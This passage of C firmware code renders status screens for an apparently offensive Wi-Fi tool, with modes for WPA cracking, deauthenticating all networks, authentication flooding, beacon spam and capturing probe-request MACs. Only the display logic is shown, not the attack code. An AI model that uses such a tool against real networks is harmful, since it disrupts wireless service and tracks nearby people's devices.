                     (unsigned long)_crackTries, (unsigned long)rate);
            snprintf(l3, sizeof(l3), "Try: %s", _crackCur);
        }
        display.drawInfoScreen("Crack WPA", l1, l2, l3, "OK=stop  Top=back");
        break;
    }

    case ST_DEAUTH_ALL:
        snprintf(l1, sizeof(l1), "Networks: %d", _count);
        snprintf(l2, sizeof(l2), "Channel: %d", (int)_chan);
        snprintf(l3, sizeof(l3), "Packets: %lu", (unsigned long)_pkts);
        display.drawInfoScreen("Deauth all", l1, l2, l3, "OK=stop  Top=back");
        break;

    case ST_AUTH_FLOOD:
        snprintf(l1, sizeof(l1), "Networks: %d", _count);
        snprintf(l2, sizeof(l2), "Channel: %d", (int)_chan);
        snprintf(l3, sizeof(l3), "Frames: %lu", (unsigned long)_pkts);
        display.drawInfoScreen("Auth flood", l1, l2, l3, "OK=stop  Top=back");
        break;

    case ST_BEACON:
        snprintf(l1, sizeof(l1), "Channel: %d", (int)_chan);
        snprintf(l2, sizeof(l2), "SSIDs: %d", kBeaconCount);
        snprintf(l3, sizeof(l3), "Packets: %lu", (unsigned long)_pkts);
        display.drawInfoScreen("Beacon spam", l1, l2, l3, "OK=stop  Top=back");
        break;

    case ST_SNIFFER: {
        const uint8_t cnt = sProbeDevCount;
        snprintf(l1, sizeof(l1), "Devices: %d", (int)cnt);
        snprintf(l2, sizeof(l2), "Channel: %d  Frames: %lu",
                 (int)_chan, (unsigned long)sProbeFrames);
        if (cnt > 0) {
            const uint8_t *m = sProbeDevs[cnt - 1];
            snprintf(l3, sizeof(l3), "%02X:%02X:%02X:%02X:%02X:%02X",
                     m[0], m[1], m[2], m[3], m[4], m[5]);
        } else {
            snprintf(l3, sizeof(l3), "--:--:--:--:--:--");
        }
        display.drawInfoScreen("Probe sniffer", l1, l2, l3, "OK=stop  Top=back");
        break;
    }

    default:
        break;
    }
}
